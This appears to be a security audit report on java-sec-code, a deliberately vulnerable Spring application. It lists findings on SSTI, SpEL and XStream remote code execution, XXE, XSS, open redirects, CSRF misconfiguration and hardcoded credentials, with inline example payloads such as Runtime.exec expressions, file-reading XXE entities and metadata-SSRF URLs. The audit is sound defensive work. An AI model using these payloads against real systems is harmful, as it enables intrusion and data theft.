- **Explanation**: The `template` request parameter (auto-bound by Spring from the query string) is passed directly, unvalidated and unescaped, into `Velocity.evaluate()`, which parses and executes it as a Velocity template. Velocity templates can invoke arbitrary Java methods via reflection. As documented in the code's own comment, an attacker can send a request such as:
  `/ssti/velocity?template=%23set($e=%22e%22);$e.getClass().forName(%22java.lang.Runtime%22)...exec(...)`
  to execute arbitrary operating-system commands (e.g., spawning a process via `java.lang.Runtime`) on the server, resulting in full remote code execution. Even the latest Velocity versions allow this when attacker-controlled input is rendered, so the only effective fix is to never pass user input as template source — treat user data as template *variables* (via the context) instead, or remove the endpoint.

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL Injection leading to Remote Code Execution in `/spel/vuln1`
- **File**: `src/main/java/org/joychou/controller/SpEL.java:24-28`
- **CWE**: CWE-917 (Improper Neutralization of Special Elements used in an Expression Language Statement) / CWE-94 (Improper Control of Generation of Code)
- **Evidence**:
```java
@RequestMapping("/spel/vuln1")
public String spel_vuln1(String value) {
    ExpressionParser parser = new SpelExpressionParser();
    return parser.parseExpression(value).getValue().toString();
}
```
- **Explanation**: The attacker-supplied request parameter `value` is parsed and evaluated directly with `SpelExpressionParser` using the default `StandardEvaluationContext`, which enables type references (`T(...)`), constructors, and arbitrary method invocation. An attacker can send `?value=T(java.lang.Runtime).getRuntime().exec('calc')` (or a reverse shell payload) to execute arbitrary operating-system commands on the server, achieving full remote code execution. Newer Spring versions can also be exploited via `T(java.lang.ProcessBuilder)` for more reliable command execution with output capture.

### [CRITICAL] SpEL Injection leading to Remote Code Execution in `/spel/vuln2`
- **File**: `src/main/java/org/joychou/controller/SpEL.java:35-42`
- **CWE**: CWE-917 / CWE-94
- **Evidence**:
```java
@RequestMapping("spel/vuln2")
public String spel_vuln2(String value) {
    StandardEvaluationContext context = new StandardEvaluationContext();
    SpelExpressionParser parser = new SpelExpressionParser();
    Expression expression = parser.parseExpression(value, new TemplateParserContext());
    Object x = expression.getValue(context);    // trigger vulnerability point
    return x.toString();   // response
}
```
- **Explanation**: Although a `TemplateParserContext` is used, the entire template string comes from attacker-controlled input, so the attacker simply wraps the payload in the `#{ ... }` template delimiters. Using the explicit `StandardEvaluationContext` (which is the powerful, unrestricted context) allows expressions such as `?value=#{T(java.lang.Runtime).getRuntime().exec('open -a Calculator')}` to execute arbitrary commands on the server. This is a full RCE with no authentication shown in the controller; the evaluated result is even echoed back in the response, aiding exploitation (e.g., reading command output via `T(java.util.Scanner)` patterns).

Note: the `/spel/sec` endpoint correctly mitigates this class of vulnerability by using `SimpleEvaluationContext.forReadOnlyDataBinding()`, which disables type references, constructors, and bean references — no vulnerability is reported there.

## src/main/java/org/joychou/controller/URLRedirect.java

### [HIGH] Open Redirect via Spring view "redirect:" prefix
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:32-34`
- **CWE**: CWE-601
- **Evidence**:
```
@GetMapping("/redirect")
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The user-controlled `url` parameter is concatenated directly to the `redirect:` view prefix with no validation. A request such as `GET /urlRedirect/redirect?url=https://evil.com` makes Spring issue a redirect to the attacker's site. Attackers abuse this in phishing campaigns (the victim sees the trusted application's domain in the link) and to bypass URL-based filters, since the trusted domain can be used as an open redirector.

### [HIGH] Open Redirect via attacker-controlled Location header
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:42-46`
- **CWE**: CWE-601
- **Evidence**:
```
String url = request.getParameter("url");
response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
response.setHeader("Location", url);
```
- **Explanation**: The `url` request parameter is placed verbatim into the `Location` response header. `GET /urlRedirect/setHeader?url=https://evil.com` causes a 301 redirect to any attacker-controlled URL. Because the redirect is 301 (permanently moved), browsers and intermediaries may cache it, amplifying the phishing impact. No scheme or host validation is performed.

### [HIGH] Open Redirect via sendRedirect with unvalidated input
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:54-57`
- **CWE**: CWE-601
- **Evidence**:
```
String url = request.getParameter("url");
response.sendRedirect(url); // 302 redirect
```
- **Explanation**: `response.sendRedirect()` receives raw user input, so `GET /urlRedirect/sendRedirect?url=https://evil.com` redirects the victim to any external URL. This enables phishing via the trusted domain and possible token/OAuth redirect_uri abuse. The secure variant `sendRedirect/sec` exists in the same class but this endpoint performs no `SecurityUtil.checkURL()` whitelist validation.

### [MEDIUM] Server-side forward to arbitrary local path (forward-based path traversal)
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:66-70`
- **CWE**: CWE-551
- **Evidence**:
```
String url = request.getParameter("url");
RequestDispatcher rd = request.getRequestDispatcher(url);
try {
    rd.forward(request, response);
```
- **Explanation**: Although a forward cannot send the victim to an external site, `getRequestDispatcher()` accepts fully qualified local paths supplied by the attacker. A request such as `GET /urlRedirect/forward?url=/WEB-INF/web.xml` (or `/WEB-INF/classes/application.properties`, `/WEB-INF/spring/...`) forwards the request to resources that the servlet container normally blocks from direct access, disclosing configuration files, hardcoded credentials, and internal endpoints. This makes the "safe" designation incorrect; the input should be restricted to a whitelist of forwardable view paths.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS via unsanitized request parameter returned in response body
- **File**: `src/main/java/org/joychou/controller/XSS.java:29-31`
- **CWE**: CWE-79
- **Evidence**:
```
    @RequestMapping("/reflect")
    @ResponseBody
    public static String reflect(String xss) {
        return xss;
    }
```
- **Explanation**: The `xss` request parameter is returned verbatim as the HTTP response body with Spring's default `text/html` content type (annotated as intentionally vulnerable "ReflectXSS"). An attacker crafts a URL such as `/xss/reflect?xss=<script>alert(1)</script>` (or an `<img src=x onerror=...>` payload) and tricks a victim into clicking it. The injected JavaScript executes in the victim's browser session on the application's origin, enabling cookie theft, session hijacking, and arbitrary actions on behalf of the user. The `encode()` helper that could mitigate this exists in the same class but is not applied here.

### [MEDIUM] Stored XSS: unvalidated parameter written into cookie and reflected back unencoded
- **File**: `src/main/java/org/joychou/controller/XSS.java:42-44`
- **CWE**: CWE-79
- **Evidence**:
```
    public String store(String xss, HttpServletResponse response) {
        Cookie cookie = new Cookie("xss", xss);
        response.addCookie(cookie);
```
- **Explanation**: The user-supplied `xss` parameter is placed directly into the `xss` cookie without any sanitization. The payload persists in the victim's browser cookie store, so the malicious markup is later replayed to the vulnerable rendering endpoint (`/xss/stored/show`) on every subsequent request without the attacker needing to send a crafted link each time. Impact includes persistent script execution in the victim's session, credential/cookie exfiltration, and drive-by compromise of subsequent visitors who follow the store link.

### [MEDIUM] Stored XSS: cookie value returned verbatim in response (sink)
- **File**: `src/main/java/org/joychou/controller/XSS.java:57-58`
- **CWE**: CWE-79
- **Evidence**:
```
    public String show(@CookieValue("xss") String xss) {
        return xss;
    }
```
- **Explanation**: The `xss` cookie value is returned directly as the `text/html` response body with no output encoding. Any attacker-controlled cookie value (set via the `/xss/stored/store` endpoint above, forged by a subdomain cookie-injection attack, or set through client-side script) executes as HTML/JavaScript when the victim visits `/xss/stored/show`. This is the second half of the stored XSS chain — the output sink that renders the persisted payload into the victim's browser.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] XStream unsafe deserialization leading to Remote Code Execution (RCE)
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28`
- **CWE**: CWE-502
- **Evidence**:
```java
String xml = WebUtils.getRequestBody(request);
XStream xstream = new XStream(new DomDriver());
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
xstream.fromXML(xml);
```
- **Explanation**: The endpoint accepts attacker-controlled XML from the request body and deserializes it with XStream after explicitly granting `AnyTypePermission.ANY`, which disables XStream's security framework and allows instantiation of arbitrary classes. An attacker can POST a crafted XML payload (e.g., `ProcessBuilder`, `ImageIO`/JDK gadget chains such as `EventHandler`, or CVE-2013-7285-style dynamic proxy chains) to `/xstream` with `Content-Type: application/xml`, achieving unauthenticated remote code execution on the server. Because `AnyTypePermission.ANY` is set, this is exploitable regardless of the XStream version — the comment suggesting updating to 1.4.11 does not mitigate the issue, since the whitelist is explicitly bypassed by the `addPermission(AnyTypePermission.ANY)` call.

## src/main/java/org/joychou/controller/XXE.java

### [HIGH] XML External Entity (XXE) injection in XMLReader-based endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:53-54`
- **CWE**: CWE-611
- **Evidence**:
```java
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: User-controlled request body is parsed by a default-configured `XMLReader` with no hardening features set (no `disallow-doctype-decl`, external entities enabled). An attacker can POST a DTD-based payload (`<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>`) to `/xxe/xmlReader/vuln` to read local files or perform SSRF against internal services.

### [HIGH] XML External Entity (XXE) injection in SAXBuilder (JDOM2) endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:92-94`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXBuilder builder = new SAXBuilder();
// org.jdom2.Document document
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: `/xxe/SAXBuilder/vuln` parses attacker-supplied XML with a default `SAXBuilder` (external entities and DTDs enabled). Exploitable for arbitrary local file disclosure and internal network SSRF.

### [HIGH] XML External Entity (XXE) injection in dom4j SAXReader endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:129-131`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXReader reader = new SAXReader();
// org.dom4j.Document document
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: `/xxe/SAXReader/vuln` parses untrusted XML with a default `dom4j` `SAXReader`, allowing entity expansion to read arbitrary local files or perform SSRF from the application server.

### [HIGH] XML External Entity (XXE) injection in SAXParser endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:166-168`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: `/xxe/SAXParser/vuln` uses a factory with default settings (external general and parameter entities permitted). A DTD payload in the POST body enables local file read and SSRF.

### [HIGH] XML External Entity (XXE) injection in Digester endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:204-205`
- **CWE**: CWE-611
- **Evidence**:
```java
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: `/xxe/Digester/vuln` parses attacker-controlled XML via commons-digester `Digester` with no entity resolution hardening, allowing file disclosure and SSRF.

### [HIGH] XXE in DocumentBuilder endpoint with reflected file content
- **File**: `src/main/java/org/joychou/controller/XXE.java:239-242`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
```
- **Explanation**: `/xxe/DocumentBuilder/vuln` parses raw request bytes with a default `DocumentBuilder`. Because the parsed node values are returned in the HTTP response (`buf.toString()` at line 255), this is a non-blind XXE: an attacker can directly exfiltrate local file contents (e.g. `/etc/passwd`, application configuration with credentials) in the response body.

### [HIGH] XInclude-based XXE injection (no disallow-doctype-decl on XInclude-aware parser)
- **File**: `src/main/java/org/joychou/controller/XXE.java:292-298`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
DocumentBuilder db = dbf.newDocumentBuilder();
StringReader sr = new StringReader(body);
InputSource is = new InputSource(sr);
Document document = db.parse(is);  // parse xml
```
- **Explanation**: `/xxe/DocumentBuilder/xinclude/vuln` explicitly enables XInclude without restricting external entity resolution. An attacker can use `<xi:include href="file:///etc/passwd" parse="text"/>` to read local files; the parsed value is logged via `response()`, facilitating exploitation.

### [HIGH] XXE injection in XMLReader obtained from unconfigured SAXParser
- **File**: `src/main/java/org/joychou/controller/XXE.java:348-351`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: `/xxe/XMLReader/vuln` obtains an `XMLReader` from a factory with default (insecure) settings and parses untrusted input, permitting DTD/external-entity attacks for local file read and SSRF.

### [HIGH] XXE via dom4j DocumentHelper (vulnerable dom4j < 2.1.1)
- **File**: `src/main/java/org/joychou/controller/XXE.java:392`
- **CWE**: CWE-611
- **Evidence**:
```java
String body = WebUtils.getRequestBody(req);
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: `/xxe/DocumentHelper/vuln` parses attacker XML with `DocumentHelper.parseText`, which provides no hardening. The in-file comment confirms this endpoint is only safe with dom4j ≥ 2.1.1 (where `ENTITY` is disabled); with the vulnerable dependency version this allows external entity resolution (file read/SSRF) at `/xxe/DocumentHelper/vuln`.

### [HIGH] XXE in Spring Data ProjectedPayload XML processing (CVE-2018-1259)
- **File**: `src/main/java/org/joychou/controller/XXE.java:419-428`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping(value = "/xmlbeam/vuln")
HttpEntity<String> post(@RequestBody UserPayload user) {
    ...
}
```
- **Explanation**: This endpoint uses Spring Data's XML projection (`@ProjectedPayload`/xmlbeam), which is subject to CVE-2018-1259: a vulnerable version of `Spring Data Commons` parses the untrusted request XML with external entities enabled. POSTing a DTD payload to `/xxe/xmlbeam/vuln` allows arbitrary local file disclosure or SSRF from the server.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XML External Entity (XXE) injection via malicious XLSX file upload
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```
public String ooxml_xxe(MultipartFile file) throws IOException {
    XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The endpoint accepts an attacker-controlled file upload and parses it with `XSSFWorkbook`, which internally unmarshals the OOXML part XML files (e.g., `[Content_Types].xml`, sheet XML, `.rels` files) without disabling external entities or DTDs. An attacker crafts an XLSX (a ZIP of XML files) whose embedded XML declares an external entity — e.g., `<!ENTITY xxe SYSTEM "file:///etc/passwd">` or an `http://` URL — and places the entity reference in the parsed content. The parser resolves the entity, and the resulting content is echoed back to the attacker in the response body (`sbResult` containing cell values is returned), enabling arbitrary local file disclosure, internal SSRF against intranet services, and potential denial of service via entity expansion ("billion laughs") / zip bombs. The code's own comments confirm the vulnerable dependency: "poi-ooxml 3.10 or below exist xxe vuln. 3.14 or below exist dos vuln." Exploitation path: POST a crafted `.xlsx` to `/ooxml/readxlsx` with an entity placed in a string cell or the `[Content_Type].xml` part.

Recommendation: upgrade poi-ooxml to 3.15+ and/or set `XMLInputFactory.SUPPORT_DTD` to false / use `WorkbookFactory.create` with entity-safe parser settings.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XXE in xlsx-streamer when parsing user-supplied XLSX file
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping("/readxlsx")
public void xllx_streamer_xxe(MultipartFile file) throws IOException {
    StreamingReader.builder().open(file.getInputStream());
}
```
- **Explanation**: An XLSX file is a ZIP archive containing XML documents (e.g., `xl/workbook.xml`). Versions of `com.monitorjbl:xlsx-streamer` below 2.1.0 parse these XML parts with an XML parser that does not disable external entities and does not support DTDs disablement. An attacker uploads a specially crafted `.xlsx` whose embedded XML contains a malicious DTD, e.g.:
  `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` and references `&xxe;` inside the workbook XML.
  When `StreamingReader.builder().open(file.getInputStream())` unzips and parses the XML, external entities are resolved, allowing:
  - **Local file disclosure** (reading arbitrary files from the server, e.g. `/etc/passwd`, configuration files with credentials).
  - **SSRF** (fetching internal-only URLs such as `http://169.254.169.254/latest/meta-data/` from cloud metadata services).
  - **DoS** via the "billion laughs" entity-expansion attack.
  The endpoint is unauthenticated in this controller and directly passes the attacker-controlled multipart stream into the vulnerable parser. The fix is to upgrade xlsx-streamer to 2.1.0 or above (as noted in the file's own comment) and, defense-in-depth, configure a hardened XML parser.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [HIGH] CSRF protection disabled by default (fail-open configuration)
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:31-32`
- **CWE**: CWE-352
- **Evidence**:
```java
@Value("${joychou.security.csrf.enabled}")
private Boolean csrfEnabled = false;
...
if (!csrfEnabled) {
    return false;
}
```
- **Explanation**: The `csrfRequestMatcher` returns `false` (no CSRF protection) whenever `csrfEnabled` is not explicitly set to `true` in configuration, and the field is initialized to `false` as a fail-open default. If the property is missing or misconfigured in any deployed profile, CSRF protection is silently disabled application-wide, allowing an attacker to forge authenticated state-changing requests (e.g. POST/PUT) against logged-in users via malicious pages or emails. The default of a security control must be "on".

### [HIGH] Authorization bypass via case-insensitive path matching (CVE-2022-22978 pattern)
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:79`
- **CWE**: CWE-178
- **Evidence**:
```java
.regexMatchers("/black_path.*").denyAll()    // 如果正则匹配到/black_path，则forbidden
```
- **Explanation**: `RegexRequestMatcher` matches the request path case-sensitively by default, while servlet containers (notably on case-insensitive filesystems such as Windows) may resolve `/Black_PATH` or `/BLACK_path` to the same resource. The code itself notes this is the CVE-2022-22978 pattern. An attacker can bypass the `denyAll()` block on `/black_path.*` by varying the case of the URL (e.g. `/Black_path/...`) and reach a restricted endpoint, defeating access control. The matcher should be `regexMatchers("/black_path.*", null, false)` (case-insensitive) or an `AntPathRequestMatcher` should be used.

### [HIGH] Hardcoded plaintext credentials
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:112-114`
- **CWE**: CWE-798
- **Evidence**:
```java
.inMemoryAuthentication()
.withUser("joychou").password("joychou123").roles("USER").and()
.withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: The admin account password (`admin123`) and user password (`joychou123`) are hardcoded in source code in plaintext with no password encoder. Anyone with access to the repository, compiled artifacts, or decompiled class files obtains valid ADMIN credentials, granting full privileged access to the application. Passwords should be injected from a secret store/encrypted config and stored with a strong one-way encoder (BCrypt, etc.). The trivially guessable password also makes brute force feasible if the login page is exposed.

### [LOW] CSRF ignore-list sourced entirely from configuration
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:34-35, 67`
- **CWE**: CWE-16
- **Evidence**:
```java
@Value("${joychou.security.csrf.exclude.url}")
private String[] csrfExcludeUrl;
...
.ignoringAntMatchers(csrfExcludeUrl)  // 不进行csrf校验的uri，多个uri使用逗号分隔
```
- **Explanation**: An arbitrary list of URIs can be excluded from CSRF protection purely via configuration, with no code-level review or least-privilege constraint. A single careless or compromised config change (e.g. `/**` in `joychou.security.csrf.exclude.url`) silently disables CSRF protection for the entire application while `csrfEnabled=true` gives the appearance of protection. There is no safeguard limiting or validating which endpoints may be exempted.

## src/main/resources/logback-online.xml

### [LOW] JMX management interface enabled in production logging configuration
- **File**: `src/main/resources/logback-online.xml:11`
- **CWE**: CWE-489 (Active Debug Code)
- **Evidence**:
```
<jmxConfigurator/>
```
- **Explanation**: The `<jmxConfigurator/>` element registers the `LogbackManager` MBean in the platform MBean server, allowing runtime modification of logger levels and triggering of configuration reload/reset through JMX. In an "online" (production) configuration this exposes a management interface: if the JVM is started with a JMX remote connector (e.g., `-Dcom.sun.management.jmxremote.port=...`) that is not sufficiently restricted (weak/absent authentication, or bound to a reachable interface), an attacker with network access to the connector can alter logging behavior at runtime — e.g., raise log levels to hide their traces or dump sensitive data into logs, or reload configuration to disrupt the service. This is an insecure production configuration rather than a directly remotely exploitable flaw, so it is rated LOW, but the management hook should be removed or JMX access strictly locked down (authentication, SSL, local-only bind).
